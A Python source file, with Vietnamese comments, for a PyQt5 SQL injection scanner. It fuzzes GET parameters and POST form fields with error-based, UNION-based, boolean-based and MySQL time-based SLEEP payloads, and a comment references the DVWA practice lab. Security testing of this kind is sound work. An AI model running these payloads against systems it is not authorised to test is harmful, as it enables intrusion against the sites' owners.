import time
import queue
import asyncio
import threading
import html
import statistics
#checkpoint



import aiohttp
from PyQt5.QtCore import QThread, pyqtSignal

from endpoint_model import Endpoint, EndpointCollection, Parameter

from difflib import SequenceMatcher

class SQLiThread(QThread):

    # scan_mode, url_goc, payload/field, loai_phat_hien
    ket_qua_scan = pyqtSignal(str, str, str, str)
    log_process = pyqtSignal(str)
    progress = pyqtSignal(int, int)            # da_quet, tong_so_job
    hoan_thanh = pyqtSignal()
    

    def __init__(
        self,
        endpoints,
        scan_mode: str = "error-based",
        num_workers: int = 2,
        concurrency_per_worker: int = 3,
    ):
        """
        endpoints: EndpointCollection hoặc list[Endpoint]
        scan_mode: 'error-based' | 'UNION-based' | 'boolean-based' | 'time-based'
        """
        super().__init__()
        if isinstance(endpoints, EndpointCollection):
            self.targets: list[Endpoint] = endpoints.to_list()
        else:
            self.targets: list[Endpoint] = list(endpoints)

        self.scan_mode = scan_mode
        self.mode_key = scan_mode.strip().lower()
        self.num_workers = max(1, num_workers)
        self.concurrency_per_worker = max(1, concurrency_per_worker)
        self.is_running = True
        if self.mode_key == "time-based":
            self.num_workers = 1
            self.concurrency_per_worker = 1
        else:
            self.num_workers = max(1, num_workers)
            self.concurrency_per_worker = max(1, concurrency_per_worker)

        # 1. Payload Error-based
        self.error_payloads = ["'", "\"", "')"]
        self.sql_errors = [
            "SQL syntax", "mysql_fetch_array", "Warning: mysql",
            "PostgreSQL query failed", "Oracle error", "Unclosed quotation mark",
        ]

        # 2. Payload UNION-based (dò từ 1 -> 8 cột trên các ngữ cảnh đóng chuỗi)
        self.union_canary = "CO_UNION"
        self.union_payloads: list[tuple[str, int]] = []
        for prefix, suffix in [("", "-- -"), ("'", "-- -"), ("\"", "-- -"), ("')", "-- -")]:
            for cols in range(1, 9):
                select_cols = ",".join([f"'{self.union_canary}'"] * cols)
                self.union_payloads.append((f"{prefix} UNION SELECT {select_cols}{suffix}", cols))

        # 3. Payload Boolean-based
        self.boolean_payloads = [
            (" AND 1=1", " AND 1=2"),
            ("' AND '1'='1", "' AND '1'='2"),
        ]

        # 4. Payload Time-based (MySQL)
        self.time_payloads = [
            " AND IF({cond},SLEEP({delay}),0)-- -",
            "' AND IF({cond},SLEEP({delay}),0)-- -",
            "\" AND IF({cond},SLEEP({delay}),0)-- -",
        ]

        self.total_jobs = 0
        self.scanned_jobs = 0

    def stop(self):
        self.is_running = False

    # ------------------------------------------------------------------
    # Xây danh sách job trước (không tốn network) — mỗi job là 1 tham số
    # ------------------------------------------------------------------
    def _build_jobs(self) -> list[dict]:
        jobs: list[dict] = []

        for endpoint in self.targets:
            # Query trên URL (GET)
            query_params = endpoint.query_parameters()
            if query_params:
                for p in query_params:
                    jobs.append({
                        "kind": "get",
                        "base_url": endpoint.url.split("?")[0],
                        "params": query_params,
                        "param_name": p.name,
                        "original_url": endpoint.url,
                    })

            # Form (POST & GET)
            for form in endpoint.forms:
                if form.is_multipart:
                    continue
                if form.is_post:
                    base_data = {pp.name: (pp.value or "") for pp in form.text_parameters}
                    if not base_data:
                        continue
                    for field in base_data:
                        jobs.append({
                            "kind": "post",
                            "action": form.action,
                            "base_data": base_data,
                            "field": field,
                            "original_url": endpoint.url,
                        })
                else:
                    params = form.text_parameters
                    if not params:
                        continue
                    for p in params:
                        jobs.append({
                            "kind": "get",
                            "base_url": form.action,
                            "params": params,
                            "param_name": p.name,
                            "original_url": endpoint.url,
                        })

        return jobs

    # ------------------------------------------------------------------
    # Điều phối đa luồng + asyncio
    # ------------------------------------------------------------------
    def run(self):
        jobs = self._build_jobs()
        self.total_jobs = len(jobs)
        self.scanned_jobs = 0

        self.log_process.emit(
            f"<b>Bắt đầu quét [{self.scan_mode}]: {len(self.targets)} endpoint ứng viên, {self.total_jobs} tham số "
        )

        if not jobs:
            self.log_process.emit("<span style='color:orange;'>Không có tham số nào để fuzz SQLi.</span>")
            self.hoan_thanh.emit()
            return

        self.q = queue.Queue()
        for j in jobs:
            self.q.put(j)
        self.lock = threading.Lock()

        threads = [
            threading.Thread(target=self._thread_main, args=(i + 1,), daemon=True)
            for i in range(self.num_workers)
        ]
        for t in threads:
            t.start()
        for t in threads:
            t.join()

        self.log_process.emit(f"<b>Hoàn tất quá trình quét [{self.scan_mode}]!</b>")
        self.hoan_thanh.emit()

    def _thread_main(self, bid: int):
        try:
            asyncio.run(self._engine(bid))
        except Exception as e:
            self.log_process.emit(f"<span style='color:red;'>[-] Luồng SQLi {bid} lỗi: {e}</span>")

    async def _engine(self, bid: int):
        timeout = aiohttp.ClientTimeout(total=15)
        connector = aiohttp.TCPConnector(limit=self.concurrency_per_worker, ssl=False)
        async with aiohttp.ClientSession(timeout=timeout, connector=connector) as session:
            tasks = [
                asyncio.create_task(self._worker(session, f"{bid}.{i + 1}"))
                for i in range(self.concurrency_per_worker)
            ]
            await asyncio.gather(*tasks, return_exceptions=True)

    async def _worker(self, session: aiohttp.ClientSession, wid: str):
        while self.is_running:
            try:
                job = self.q.get_nowait()
            except queue.Empty:
                break
            try:
                await self._process_job(session, job, wid)
            except Exception as e:
                msg = str(e).splitlines()[0] if str(e) else type(e).__name__
                self.log_process.emit(f"<span style='color:red;'>[-] W{wid} lỗi: {msg}</span>")
            finally:
                with self.lock:
                    self.scanned_jobs += 1
                    scanned = self.scanned_jobs
                self.progress.emit(scanned, self.total_jobs)

    async def _process_job(self, session: aiohttp.ClientSession, job: dict, wid: str):
        if job["kind"] == "get":
            await self._fuzz_get(session, job, wid)
        else:
            await self._fuzz_post(session, job, wid)
            
    @staticmethod
    def _similarity(a: str, b: str) -> float:
        if not a and not b:
            return 1.0
        return SequenceMatcher(None, a, b).ratio()

    # ------------------------------------------------------------------
    # Helper dựng URL GET
    # ------------------------------------------------------------------
    @staticmethod
    @staticmethod
    def build_url_get(
        base_url: str,
        params: list[Parameter],
        target_param: str,
        payload: str,
        override_value: str | None = None,
    ) -> str:
        parts = []
        for p in params:
            val = p.value or ""
            if p.name == target_param:
                # Nếu tham số gốc rỗng (vd ?id=), dùng mặc định "1" để tránh đoản mạch SQL
                base_val = override_value if override_value is not None else (val or "1")
                parts.append(f"{p.name}={base_val}{payload}")
            else:
                parts.append(f"{p.name}={val}")
        return f"{base_url}?{'&'.join(parts)}"

    # ------------------------------------------------------------------
    # Điều hướng GET theo từng kỹ thuật
    # ------------------------------------------------------------------
    async def _fuzz_get(self, session: aiohttp.ClientSession, job: dict, wid: str):
        param_name = job["param_name"]
        original_url = job["original_url"]

        self.log_process.emit(
            f"[W{wid}] [{self.scan_mode}] Đang quét tham số: "
            f"<i style='color:green'>{param_name}</i> ({original_url})"
        )

        if self.mode_key == "error-based":
            await self._test_error_get(session, job)
        elif self.mode_key == "union-based":
            await self._test_union_get(session, job)
        elif self.mode_key == "boolean-based":
            await self._test_boolean_get(session, job)
        elif self.mode_key == "time-based":
            await self._test_time_get(session, job)

    async def _test_error_get(self, session: aiohttp.ClientSession, job: dict):
        base_url, params, param_name, original_url = (
            job["base_url"], job["params"], job["param_name"], job["original_url"]
        )
        for payload in self.error_payloads:
            if not self.is_running:
                return
            url = self.build_url_get(base_url, params, param_name, payload)
            try:
                async with session.get(url) as resp:
                    text = await resp.text(errors="ignore")
                for error in self.sql_errors:
                    if error.lower() in text.lower():
                        self.ket_qua_scan.emit(
                            self.scan_mode, original_url, f"{param_name}={payload}", f"Error-based: {error}"
                        )
                        self.log_process.emit(
                            f"<b style='color:red'>[!] Phát hiện Error-based tại tham số: "
                            f"{param_name} trên url: {original_url}</b>"
                        )
                        return
            except Exception:
                pass

    async def _test_union_get(self, session: aiohttp.ClientSession, job: dict):
        base_url, params, param_name, original_url = (
            job["base_url"], job["params"], job["param_name"], job["original_url"]
        )
        for payload, cols in self.union_payloads:
            if not self.is_running:
                return
            for override in (None, "-1"):
                url = self.build_url_get(base_url, params, param_name, payload, override_value=override)
                try:
                    async with session.get(url) as resp:
                        text = await resp.text(errors="ignore")
                        unescaped = html.unescape(text)
                    plain_count = unescaped.count(self.union_canary)
                    quoted_count = unescaped.count(f"'{self.union_canary}'")
                    if plain_count > quoted_count:
                        self.ket_qua_scan.emit(
                            self.scan_mode,
                            original_url,
                            f"{param_name}={payload}",
                            f"UNION-based ({cols} cột)",
                        )
                        self.log_process.emit(
                            f"<b style='color:red'>[!] Phát hiện UNION-based ({cols} cột) tại tham số: "
                            f"{param_name} trên url: {original_url}</b>"
                        )
                        return
                except Exception:
                    pass
                
    async def _test_boolean_get(self, session: aiohttp.ClientSession, job: dict):
        base_url, params, param_name, original_url = (
            job["base_url"], job["params"], job["param_name"], job["original_url"]
        )

        # Dùng "1" nếu tham số trên form/URL đang rỗng để đảm bảo truy vấn gốc hợp lệ
        clean_url = self.build_url_get(base_url, params, param_name, "")
        try:
            async with session.get(clean_url) as r_base:
                s_base = r_base.status
                if s_base >= 400:
                    return
                t_base = await r_base.text(errors="ignore")
        except Exception:
            return

        for payload_true, payload_false in self.boolean_payloads:
            if not self.is_running:
                return
            url_true = self.build_url_get(base_url, params, param_name, payload_true)
            url_false = self.build_url_get(base_url, params, param_name, payload_false)
            try:
                async with session.get(url_true) as r1:
                    s1 = r1.status
                    t1 = await r1.text(errors="ignore")
                async with session.get(url_false) as r2:
                    s2 = r2.status
                    t2 = await r2.text(errors="ignore")

                if s1 in (429, 502, 503, 504) or s2 in (429, 502, 503, 504):
                    continue

                sim_true_base = self._similarity(t1, t_base)
                sim_false_base = self._similarity(t2, t_base)
                sim_true_false = self._similarity(t1, t2)

                if sim_true_base < 0.05:
                    await asyncio.sleep(0.1)
                    async with session.get(url_true) as r1_retry:
                        s1 = r1_retry.status
                        t1 = await r1_retry.text(errors="ignore")
                        sim_true_base = self._similarity(t1, t_base)

                # Nhánh 1: TRUE giữ 200 OK giống Base, FALSE chuyển sang 404 (đặc trưng DVWA sqli_blind)
                status_blind = (s_base == 200 and s1 == 200 and s2 == 404 and sim_true_base >= 0.98)

                # Nhánh 2: Cả 2 cùng 200 OK nhưng FALSE làm mất khối dữ liệu so với TRUE (đặc trưng DVWA sqli)
                content_blind = (
                    s1 == 200 and s2 == 200
                    and sim_true_base >= 0.985
                    and sim_true_false < 0.995
                    and (sim_true_base - sim_false_base) >= 0.005
                )

                if status_blind or content_blind:
                    self.log_process.emit(
                        f"<b style='color:red'>[!] Phát hiện Boolean-based (status blind) tại tham số: "
                        f"{param_name} trên url: {original_url}, base: {s_base}, true: {s1}, false: {s2} "
                        f"(True~Base: {sim_true_base:.1%}, False~Base: {sim_false_base:.1%})</b>"
                    )
                    self.ket_qua_scan.emit(
                        self.scan_mode,
                        original_url,
                        f"{param_name}={payload_true}", 
                        f"Boolean-based (True~Base: {sim_true_base:.1%}, False~Base: {sim_false_base:.1%})",
                    )
                    return
            except Exception:
                pass

    async def _test_time_get(self, session: aiohttp.ClientSession, job: dict):
        param_name, original_url = job["param_name"], job["original_url"]

        for tpl in self.time_payloads:
            if not self.is_running:
                return
            result = await self._calibrate_time(session, job, tpl)
            if result is not None:
                fast, slow, delay = result
                confirmed_payload = tpl.format(cond="1=1", delay=delay)
                self.ket_qua_scan.emit(
                    self.scan_mode,
                    original_url,
                    f"{param_name}={confirmed_payload}",
                    f"Time-based (1=0: {fast:.2f}s | 1=1: {slow:.2f}s | delay={delay}s)",
                )
                self.log_process.emit(
                    f"<b style='color:red'>[!] Phát hiện Time-based tại tham số: "
                    f"{param_name} trên url: {original_url}</b>"
                )
                return

    async def _measure_get_time(
        self, session: aiohttp.ClientSession, url: str, timeout_sec: float = 12.0
    ) -> float | None:
        start = time.monotonic()
        try:
            async with session.get(url, timeout=aiohttp.ClientTimeout(total=timeout_sec)) as resp:
                await resp.read()
            return time.monotonic() - start
        except Exception:
            return None

    # ------------------------------------------------------------------
    # Điều hướng POST theo từng kỹ thuật
    # ------------------------------------------------------------------
    async def _fuzz_post(self, session: aiohttp.ClientSession, job: dict, wid: str):
        field = job["field"]
        original_url = job["original_url"]

        self.log_process.emit(
            f"[W{wid}] [{self.scan_mode}] Đang quét field form (POST): "
            f"<i style='color:green'>{field}</i> ({original_url})"
        )

        if self.mode_key == "error-based":
            await self._test_error_post(session, job)
        elif self.mode_key == "union-based":
            await self._test_union_post(session, job)
        elif self.mode_key == "boolean-based":
            await self._test_boolean_post(session, job)
        elif self.mode_key == "time-based":
            await self._test_time_post(session, job)

    async def _test_error_post(self, session: aiohttp.ClientSession, job: dict):
        action, base_data, field, original_url = (
            job["action"], job["base_data"], job["field"], job["original_url"]
        )
        for payload in self.error_payloads:
            if not self.is_running:
                return
            data = base_data.copy()
            data[field] = f"{data[field]}{payload}"
            try:
                async with session.post(action, data=data) as resp:
                    text = await resp.text(errors="ignore")
                for error in self.sql_errors:
                    if error.lower() in text.lower():
                        self.ket_qua_scan.emit(
                            self.scan_mode,
                            original_url,
                            f"Ô: {field} | Payload: {payload}",
                            f"POST Error-based ({error})",
                        )
                        self.log_process.emit(
                            f"<b style='color:red'>[!] PHÁT HIỆN POST Error-based tại Form: "
                            f"{original_url} (Ô: {field})</b>"
                        )
                        return
            except Exception:
                pass

    async def _test_union_post(self, session: aiohttp.ClientSession, job: dict):
        action, base_data, field, original_url = (
            job["action"], job["base_data"], job["field"], job["original_url"]
        )
        for payload, cols in self.union_payloads:
            if not self.is_running:
                return
            for base_val in (base_data[field], "-1"):
                data = base_data.copy()
                data[field] = f"{base_val}{payload}"
                try:
                    async with session.post(action, data=data) as resp:
                        text = await resp.text(errors="ignore")
                        unescaped = html.unescape(text)
                    plain_count = unescaped.count(self.union_canary)
                    quoted_count = unescaped.count(f"'{self.union_canary}'")
                    if plain_count > quoted_count:
                        self.ket_qua_scan.emit(
                            self.scan_mode,
                            original_url,
                            f"Ô: {field} | Payload: {payload}",
                            f"POST UNION-based ({cols} cột)",
                        )
                        self.log_process.emit(
                            f"<b style='color:red'>[!] PHÁT HIỆN POST UNION-based ({cols} cột) tại Form: "
                            f"{original_url} (Ô: {field})</b>"
                        )
                        return
                except Exception:
                    pass

    async def _test_boolean_post(self, session: aiohttp.ClientSession, job: dict):
        action, base_data, field, original_url = (
            job["action"], job["base_data"], job["field"], job["original_url"]
        )

        # Điền "1" cho các ô input đang rỗng để đảm bảo mệnh đề AND có giá trị nền hợp lệ
        filled_base = {k: (v if v != "" else "1") for k, v in base_data.items()}

        try:
            async with session.post(action, data=filled_base) as r_base:
                s_base = r_base.status
                # Chỉ bỏ qua nếu endpoint không tồn tại/sai method/quá tải;
                # giữ lại 400/401 vì form đăng nhập gửi dữ liệu mặc định thường trả về mã này
                if s_base in (404, 405, 429) or s_base >= 500:
                    return
                t_base = await r_base.text(errors="ignore")
        except Exception:
            return

        for payload_true, payload_false in self.boolean_payloads:
            if not self.is_running:
                return
            data_true = filled_base.copy()
            data_false = filled_base.copy()
            data_true[field] = f"{data_true[field]}{payload_true}"
            data_false[field] = f"{data_false[field]}{payload_false}"

            try:
                async with session.post(action, data=data_true) as r1:
                    s1 = r1.status
                    t1 = await r1.text(errors="ignore")
                async with session.post(action, data=data_false) as r2:
                    s2 = r2.status
                    t2 = await r2.text(errors="ignore")

                if s1 in (429, 502, 503, 504) or s2 in (429, 502, 503, 504):
                    continue

                sim_true_base = self._similarity(t1, t_base)
                sim_false_base = self._similarity(t2, t_base)
                sim_true_false = self._similarity(t1, t2)
                
                if sim_true_base < 0.05:
                    await asyncio.sleep(0.1)
                    async with session.post(action, data=data_true) as r1_retry:
                        s1 = r1_retry.status
                        t1 = await r1_retry.text(errors="ignore")
                        sim_true_base = self._similarity(t1, t_base)

                # Nhánh 1: TRUE giữ 200 OK giống Base, FALSE chuyển sang 404
                status_blind = (s_base == 200 and s1 == 200 and s2 == 404 and sim_true_base >= 0.98)

                # Nhánh 2: Cùng mã trạng thái với Base nhưng FALSE làm mất/thay đổi khối dữ liệu so với TRUE
                content_blind = (
                    s1 == s_base and s2 == s_base
                    and sim_true_base >= 0.985
                    and sim_true_false < 0.995
                    and (sim_true_base - sim_false_base) >= 0.005
                )

                if status_blind or content_blind:
                    self.log_process.emit(
                        f"<b style='color:red'>[!] Phát hiện Boolean-based (status blind) tại tham số: "
                        f"{param_name} trên url: {original_url}, base: {s_base}, true: {s1}, false: {s2} "
                        f"(True~Base: {sim_true_base:.1%}, False~Base: {sim_false_base:.1%})</b>"
                    )
                    self.ket_qua_scan.emit(
                        self.scan_mode,
                        original_url,
                        f"Ô: {field} | Payload: {payload_true}",
                        f"POST Boolean-based (True~Base: {sim_true_base:.1%}, False~Base: {sim_false_base:.1%})",
                    )
                    return
            except Exception:
                pass

    async def _test_time_post(self, session: aiohttp.ClientSession, job: dict):
        field, original_url = job["field"], job["original_url"]

        for tpl in self.time_payloads:
            if not self.is_running:
                return
            result = await self._calibrate_time(session, job, tpl)
            if result is not None:
                fast, slow, delay = result
                confirmed_payload = tpl.format(cond="1=1", delay=delay)
                self.ket_qua_scan.emit(
                    self.scan_mode,
                    original_url,
                    f"Ô: {field} | Payload: {confirmed_payload}",
                    f"POST Time-based (1=0: {fast:.2f}s | 1=1: {slow:.2f}s | delay={delay}s)",
                )
                self.log_process.emit(
                    f"<b style='color:red'>[!] PHÁT HIỆN POST Time-based tại Form: "
                    f"{original_url} (Ô: {field})</b>"
                )
                return
            
    async def _measure_post_time(
        self, session: aiohttp.ClientSession, action: str, data: dict, timeout_sec: float = 12.0
    ) -> float | None:
        start = time.monotonic()
        try:
            async with session.post(action, data=data, timeout=aiohttp.ClientTimeout(total=timeout_sec)) as resp:
                await resp.read()
            return time.monotonic() - start
        except Exception:
            return None
        
    async def _probe_time(
        self, session: aiohttp.ClientSession, job: dict, payload: str, timeout_sec: float
    ) -> float | None:
        """Gửi 1 payload thăm dò (GET hoặc POST) và trả về thời gian phản hồi (giây)."""
        timeout = aiohttp.ClientTimeout(total=timeout_sec)
        started = time.perf_counter()
        try:
            if job["kind"] == "get":
                url = self.build_url_get(job["base_url"], job["params"], job["param_name"], payload)
                async with session.get(url, timeout=timeout) as resp:
                    await resp.read()
            else:
                base_data = job["base_data"]
                field = job["field"]
                base_val = base_data[field] or "1"
                data = base_data.copy()
                data[field] = f"{base_val}{payload}"
                async with session.post(job["action"], data=data, timeout=timeout) as resp:
                    await resp.read()
            return time.perf_counter() - started
        except Exception:
            return None

    async def _calibrate_time(
        self, session: aiohttp.ClientSession, job: dict, template: str
    ) -> tuple[float, float, float] | None:
        """Hiệu chỉnh ngưỡng thời gian bằng mẫu đối chứng 1=0 (fast) và 1=1 (slow).
        Trả về (fast_median, slow_median, sleep_delay) nếu xác nhận có lỗ hổng, ngược lại None."""
        sleep_delay = 0.5  # Khởi đầu 0.5s để quét nhanh, tự nhân đôi nếu mạng nhiễu

        for _ in range(3):
            if not self.is_running:
                return None

            req_timeout = max(10.0, sleep_delay * 5 + 5.0)
            payload_false = template.format(cond="1=0", delay=sleep_delay)
            payload_true = template.format(cond="1=1", delay=sleep_delay)

            # 1. Lấy 5 mẫu điều kiện SAI (1=0) để đo thời gian nền và độ nhiễu mạng (jitter)
            fast_samples: list[float] = []
            for _ in range(5):
                if not self.is_running:
                    return None
                t = await self._probe_time(session, job, payload_false, req_timeout)
                if t is None:
                    return None
                fast_samples.append(t)

            # 2. Lấy 3 mẫu điều kiện ĐÚNG (1=1) để đo thời gian kích hoạt SLEEP
            slow_samples: list[float] = []
            for _ in range(3):
                if not self.is_running:
                    return None
                t = await self._probe_time(session, job, payload_true, req_timeout)
                if t is None:
                    return None
                slow_samples.append(t)

            fast = statistics.median(fast_samples)
            slow = statistics.median(slow_samples)
            jitter = statistics.median(abs(s - fast) for s in fast_samples)

            # Ngưỡng động: chênh lệch phải lớn hơn tối thiểu 70% sleep_delay và gấp 8 lần độ nhiễu
            min_diff = max(sleep_delay * 0.7, jitter * 8)
            if (slow - fast) > min_diff:
                return fast, slow, sleep_delay

            # Nếu mạng rất ổn định (jitter thấp) mà slow hoàn toàn không trễ -> thoát sớm khỏi ngữ cảnh này
            if jitter * 8 < sleep_delay * 0.5 and (slow - fast) < sleep_delay * 0.3:
                return None

            # Mạng nhiễu cao -> nhân đôi thời gian ngủ và thử lại vòng tiếp theo
            sleep_delay *= 2

        return None